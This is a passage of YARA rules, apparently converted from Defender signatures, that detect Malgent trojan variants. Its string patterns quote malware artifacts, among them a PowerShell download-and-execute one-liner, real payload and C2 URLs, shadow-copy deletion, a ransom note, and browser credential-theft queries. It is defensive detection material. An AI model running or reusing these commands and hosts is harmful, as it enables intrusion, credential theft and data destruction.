        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "C6/clientWin/cmd.Executeshellcode" ascii //weight: 3
        $x_2_2 = "C6/clientWin/cmd.injectWithDelay" ascii //weight: 2
        $x_2_3 = "C6/clientWin/cmd.ExecuteCommand" ascii //weight: 2
        $x_2_4 = "C6/clientWin/cmd.uploadFile" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_43
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.(*gbOyi3JZsYoIY1).dXhexAElp" ascii //weight: 3
        $x_3_2 = "main.(*mz1l5F5XpoFTtY).dXhexAElp" ascii //weight: 3
        $x_2_3 = "main.qbdKoh9YdBv" ascii //weight: 2
        $x_1_4 = "main.qbdKoh9YdBv.func1" ascii //weight: 1
        $x_1_5 = "main.qbdKoh9YdBv.func2" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_3_*) and 2 of ($x_1_*))) or
            ((2 of ($x_3_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_44
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.(*gbOyi3JZsYoIY1).dXhexAElp" ascii //weight: 3
        $x_3_2 = "main.(*mz1l5F5XpoFTtY).dXhexAElp" ascii //weight: 3
        $x_2_3 = "main.qbdKoh9YdBv" ascii //weight: 2
        $x_1_4 = "main.qbdKoh9YdBv.func1" ascii //weight: 1
        $x_1_5 = "main.qbdKoh9YdBv.func2" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_45
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "module-recovery.dll" ascii //weight: 3
        $x_3_2 = "recovery.collect" ascii //weight: 3
        $x_2_3 = "browser.profile_clone" ascii //weight: 2
        $x_2_4 = "chromium wallets" ascii //weight: 2
        $x_2_5 = "error: recovery fault code=0x%08lX (thread contained)" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_46
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "main.uploadedSetCacheFile" ascii //weight: 3
        $x_3_2 = "main.appendUploadedSetEntry" ascii //weight: 3
        $x_3_3 = "main.passwordsAndUpload" ascii //weight: 3
        $x_2_4 = "main.collectDefenderExclusions" ascii //weight: 2
        $x_2_5 = "main.startKeylogCollector" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_47
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "IDVLBS=" wide //weight: 2
        $x_2_2 = "AutoVLBS.exe" wide //weight: 2
        $x_1_3 = "WriteConfig" ascii //weight: 1
        $x_2_4 = "patchConfig" ascii //weight: 2
        $x_2_5 = "EditIDConfig" ascii //weight: 2
        $x_2_6 = "https://kiemhiepchinhtong.vn/" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_48
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "ox_implant_run" ascii //weight: 3
        $x_2_2 = "rem ox-copy-loader" ascii //weight: 2
        $x_2_3 = "\"preinstall\": \"" ascii //weight: 2
        $x_3_4 = "!(exc|ps|download|shell|screenshot|uninfect|upload|ls|kill|getfile|grab)\\s*([\\s\\S]{0,2000})" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_49
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "HELLO|%s|%s|%s|%s|%s|v3.1F|%s|%s|%s" ascii //weight: 3
        $x_3_2 = "onem_h_save" ascii //weight: 3
        $x_2_3 = "https://steamcommunity.com/id/765611494783180978/" ascii //weight: 2
        $x_1_4 = "Global\\{{5E19FABB-B671-B536-92A5-157293AE5C30}}" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_50
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "\\config\\loginusers.vdf" ascii //weight: 3
        $x_2_2 = "SteamPath" ascii //weight: 2
        $x_2_3 = "ActiveUser" ascii //weight: 2
        $x_1_4 = "machine.id" wide //weight: 1
        $x_2_5 = "display_remoting" ascii //weight: 2
        $x_2_6 = "no H264 encoder could be opened (tried nvenc, amf, h264_mf)" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_51
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "X-SkinPlus-Proof:" ascii //weight: 3
        $x_3_2 = "/loader/v2/diagnostics" ascii //weight: 3
        $x_2_3 = "mapped_manifest_failed" ascii //weight: 2
        $x_1_4 = "download_verification_failed" ascii //weight: 1
        $x_2_5 = "remote_write_failed" ascii //weight: 2
        $x_1_6 = "image_mapping" ascii //weight: 1
        $x_1_7 = "cs2.exe" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_52
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "17"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "lxmcsm.exe" ascii //weight: 3
        $x_3_2 = "lxm_run_done.flag" ascii //weight: 3
        $x_3_3 = "Run key already written before, skip" ascii //weight: 3
        $x_2_4 = "DelayedRunKeyThread create failed" ascii //weight: 2
        $x_2_5 = "Mutex exists, exit" ascii //weight: 2
        $x_2_6 = "Copy CreateProcess failed: %lu" ascii //weight: 2
        $x_2_7 = "lxm.log" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_53
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "DumpCredentials" ascii //weight: 3
        $x_2_2 = "SuperDump.pdb" ascii //weight: 2
        $x_2_3 = "netsh wlan export profile  key=clear" wide //weight: 2
        $x_2_4 = "\\Software\\Martin Prikryl\\WinSCP 2" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_54
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "NetworkDrvr_new.exe" wide //weight: 3
        $x_3_2 = "%LOCALAPPDATA%\\RustDesk\\RustDesk.exe" wide //weight: 3
        $x_3_3 = "C:\\Windows\\System32\\RustDesk.exe" wide //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_55
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "ftp://ftp.vietnam852.com/down.exe" ascii //weight: 3
        $x_2_2 = "MicrosoftEdgeUpdate_mutex" ascii //weight: 2
        $x_2_3 = "C:\\Users\\Public\\MicrosoftEdgeUpdate" ascii //weight: 2
        $x_2_4 = "cmd /c curl -s -u 123:123 -o " ascii //weight: 2
        $x_2_5 = " /sc HOURLY /mo 1 /f" ascii //weight: 2
        $x_2_6 = " /ru SYSTEM /rl HIGHEST" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_56
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "cyberstrike-ai/tmp/c2/payloads/build-32a05e66" ascii //weight: 3
        $x_3_2 = "main.tcpFetchEncryptedFile" ascii //weight: 3
        $x_2_3 = "main.getTimeoutFromPayload" ascii //weight: 2
        $x_2_4 = "schtasksH9" ascii //weight: 2
        $x_2_5 = "downloadH9" ascii //weight: 2
        $x_1_6 = "main.taskScreenshot" ascii //weight: 1
        $x_1_7 = "main.taskKillProc" ascii //weight: 1
        $x_1_8 = "main.taskUpload" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_3_*) and 2 of ($x_2_*) and 3 of ($x_1_*))) or
            ((1 of ($x_3_*) and 3 of ($x_2_*) and 1 of ($x_1_*))) or
            ((2 of ($x_3_*) and 1 of ($x_2_*) and 2 of ($x_1_*))) or
            ((2 of ($x_3_*) and 2 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_57
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "pork-relay.xyz" wide //weight: 3
        $x_3_2 = "MicrosoftEdgeUpdateTaskMachineMiner_MS" wide //weight: 3
        $x_3_3 = "/api/static/Office365" wide //weight: 3
        $x_1_4 = "xmrig.exe" wide //weight: 1
        $x_1_5 = "watch.beat" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_1_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_58
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "HttpCgiModule.dll" ascii //weight: 2
        $x_3_2 = "Feature code found AND request from Google search, injecting JS" ascii //weight: 3
        $x_3_3 = "Googlebot detected and feature code found, proxying request" ascii //weight: 3
        $x_3_4 = "JS Injection WriteEntityChunks result: %d, bytes sent: %d" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_59
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Add-MpPreference -ExclusionProcess '" wide //weight: 3
        $x_3_2 = "create Sims4DLCService binPath= \"" wide //weight: 3
        $x_2_3 = "HolderBase64Chunks" ascii //weight: 2
        $x_2_4 = "ServiceBase64Chunks" ascii //weight: 2
        $x_2_5 = "SupportBase64Chunks" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_60
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "16"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "BypassLoader" ascii //weight: 3
        $x_3_2 = "ApplyBypass" ascii //weight: 3
        $x_2_3 = "Ring2Anim" ascii //weight: 2
        $x_2_4 = "TELEGRAM BYPASS" wide //weight: 2
        $x_2_5 = "DISCORD BYPASS" wide //weight: 2
        $x_2_6 = "ROBLOX BYPASS" wide //weight: 2
        $x_2_7 = "/WpfLoader;component/mainwindow.xaml" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_61
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "18"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "win.token.steal" ascii //weight: 3
        $x_2_2 = "could not steal token" ascii //weight: 2
        $x_3_3 = "win.inject.shellcode" ascii //weight: 3
        $x_3_4 = "win.inject.dll" ascii //weight: 3
        $x_3_5 = "reflective DLL injection requires an x64 target" ascii //weight: 3
        $x_2_6 = "reflective loader bytes are missing" ascii //weight: 2
        $x_2_7 = "method must be win32, syscall or apc" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_62
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "16"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "tokens/grab_diagnostics.txt" ascii //weight: 3
        $x_3_2 = "tokenpush-report.zip" ascii //weight: 3
        $x_2_3 = "discord/tokens.txt" ascii //weight: 2
        $x_2_4 = "session/cookies.json" ascii //weight: 2
        $x_2_5 = "\\.aws\\credentials" wide //weight: 2
        $x_2_6 = "\\.git-credentials" wide //weight: 2
        $x_2_7 = "https://discordapp.com/api/webhooks/" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_63
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "http://18.183.94.114:7777/BadPotato.exe" wide //weight: 3
        $x_3_2 = "DownloadAndExecute" ascii //weight: 3
        $x_2_3 = "The assembly does not define aaadan endadadtry point." wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_64
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "=== DWM Payload Loaded (PID %lu) ===" ascii //weight: 2
        $x_2_2 = "HOOK: WdaValidator installed @ 0x%p" ascii //weight: 2
        $x_3_3 = "WDA_DISPATCH: BLOCKED 0x11 (#%d)" ascii //weight: 3
        $x_3_4 = "WDA_BYPASS: APPLIED %d patches" ascii //weight: 3
        $x_2_5 = "WDA_BYPASS: FinalCapture succeeded!" ascii //weight: 2
        $x_3_6 = "STEALTH: PE headers wiped (%p)" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_65
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = ".rinacampbell96-sippotrans-com-5f1628e8" wide //weight: 3
        $x_3_2 = "/download/modules_x86.zip" wide //weight: 3
        $x_3_3 = "/download/manifest_x86.dat" wide //weight: 3
        $x_3_4 = "ProSettings.cfg" wide //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_66
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "14"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "[*] manual_map called - forcing temp staging" ascii //weight: 3
        $x_2_2 = "[+] encrypted payload read" ascii //weight: 2
        $x_2_3 = "[+] payload decrypted" ascii //weight: 2
        $x_2_4 = "[!] CreateProcessA staged, GLE:" ascii //weight: 2
        $x_3_5 = "schtasks /create /TN \"SystemMaintenance\" /TR \"" ascii //weight: 3
        $x_2_6 = "schtasks /Run /TN \"SystemMaintenance\"" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_67
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Exmple:exe -i Result.txt -u user.txt -p pass.txt -t 500 -o out.txt -q 2018.sql" wide //weight: 3
        $x_2_2 = "ThCrack" ascii //weight: 2
        $x_3_3 = "http://site.vietnam852.com" wide //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_68
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "download <url> <destination> <action0/1>" ascii //weight: 2
        $x_2_2 = "execute <visibility> <file> [parameters]" ascii //weight: 2
        $x_3_3 = "udp <host> <# of packets> <packet size> <delay> [port]" ascii //weight: 3
        $x_3_4 = "SYN flooding [%s:%s] for %s seconds" ascii //weight: 3
        $x_3_5 = "PRIVMSG %s :finished sending packets to %s." ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_69
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "21"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "%s\\Browser\\Passwords\\*" ascii //weight: 3
        $x_2_2 = "signon_realm" ascii //weight: 2
        $x_2_3 = "username_value" ascii //weight: 2
        $x_1_4 = "action_url" ascii //weight: 1
        $x_2_5 = "credit_cards" ascii //weight: 2
        $x_2_6 = "local_ibans" ascii //weight: 2
        $x_2_7 = "Wallets\\" ascii //weight: 2
        $x_2_8 = "GoogleAuthenticator" ascii //weight: 2
        $x_2_9 = "Devolutions\\Remote Desktop Manager" ascii //weight: 2
        $x_1_10 = "\\Moonchild Productions\\Pale Moon" ascii //weight: 1
        $x_1_11 = "nss3.dll" ascii //weight: 1
        $x_1_12 = "mozglue.dll" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_70
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "17"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "FENNEC_CONFIG_START" ascii //weight: 3
        $x_3_2 = "Config loaded successfully - Host: %s, Port: %d, Group: %s" ascii //weight: 3
        $x_3_3 = "Payload injected and running in memory as" ascii //weight: 3
        $x_3_4 = "HandleProcessHollowing: resolved target=" ascii //weight: 3
        $x_3_5 = "HandleProcessHollowingExec v16: executing" ascii //weight: 3
        $x_2_6 = "kill_browsers" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_71
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "14"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Dead drop: %s (sw: %s)" ascii //weight: 3
        $x_3_2 = "C2 unreachable after %lu attempts (loop ended at %lu)" ascii //weight: 3
        $x_2_3 = "Protocol v3" ascii //weight: 2
        $x_2_4 = "[etw] patches=%d" ascii //weight: 2
        $x_2_5 = "Content-Disposition: form-data; name=\"build_id\"" ascii //weight: 2
        $x_2_6 = "https://telegram.me/mon0cot/gate" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_72
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "cmd.exe /c \"powershell -command \"& { (New-Object System.Net.WebClient)" ascii //weight: 3
        $x_3_2 = "DownloadFile('https://gop2p.hb.ru-msk.vkcs.cloud/x', '%UserProfile%\\AppData\\Local\\x')" ascii //weight: 3
        $x_3_3 = "\"&&type %UserProfile%\\AppData\\Local\\x|cmd&&del %UserProfile%\\AppData\\Local\\x\"" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_73
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "28"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Google_OAuth2_Refresh_Tokens.txt" ascii //weight: 3
        $x_2_2 = "Refresh Token:" ascii //weight: 2
        $x_3_3 = "FROM token_service" ascii //weight: 3
        $x_2_4 = "encrypted_token" ascii //weight: 2
        $x_3_5 = "Google_Saved_Logins.txt" ascii //weight: 3
        $x_3_6 = "FROM logins" ascii //weight: 3
        $x_2_7 = "password_value" ascii //weight: 2
        $x_3_8 = "FROM cookies" ascii //weight: 3
        $x_2_9 = "SELECT host_key, is_secure, path, is_httponly," ascii //weight: 2
        $x_2_10 = "Cookies_Filtered_NoTrash.txt" ascii //weight: 2
        $x_3_11 = "encrypted FROM credit_cards" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_74
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "domain_password" wide //weight: 3
        $x_3_2 = "domain_visible_password" wide //weight: 3
        $x_2_3 = "%*s**CREDENTIAL**" wide //weight: 2
        $x_2_4 = "%*s  CredentialBlob :" wide //weight: 2
        $x_2_5 = "%*s**LEGACY CREDENTIAL**" wide //weight: 2
        $x_1_6 = "CredEnumerateW" ascii //weight: 1
        $x_1_7 = "LsaQuerySecret" ascii //weight: 1
        $x_1_8 = "LsaRetrievePrivateData" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_75
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "phase 0: sabotage recovery surfaces" ascii //weight: 2
        $x_3_2 = "cmd.exe /c vssadmin.exe delete shadows /all /quiet >nul 2>&1" wide //weight: 3
        $x_3_3 = "Your files have been encrypted with AES-256." ascii //weight: 3
        $x_2_4 = "KEYBLOB:" ascii //weight: 2
        $x_3_5 = "To restore your files, acquire the one-time release token." ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_76
{
